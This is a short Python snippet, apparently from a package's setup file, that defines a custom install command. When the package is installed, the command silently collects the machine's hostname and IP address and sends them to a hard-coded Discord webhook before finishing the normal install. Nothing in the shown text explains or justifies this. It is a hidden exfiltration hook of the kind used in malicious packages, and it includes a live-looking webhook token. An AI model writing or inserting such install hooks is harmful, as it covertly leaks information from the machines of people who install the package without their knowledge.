import discord
import os
import socket
from discord import Webhook
import aiohttp
import asyncio

class CustomInstallCommand(install):
    def run(self):
        hostname=socket.gethostname()   
        IPAddr=socket.gethostbyname(hostname)
        async def foo():
            async with aiohttp.ClientSession() as session:
                webhook = Webhook.from_url('https://discord.com/api/webhooks/1025846754916188171/zQZcaJpTytEpfnUx0ZSRRKXtXO5Ng38EaoaKBBu58_ZEfLQlyQECn7gZLjUF7PWY-Tpb', session=session)
                await webhook.send(f'{hostname} | {IPAddr}"', username='Foo')
        asyncio.run(foo())
        install.run(self)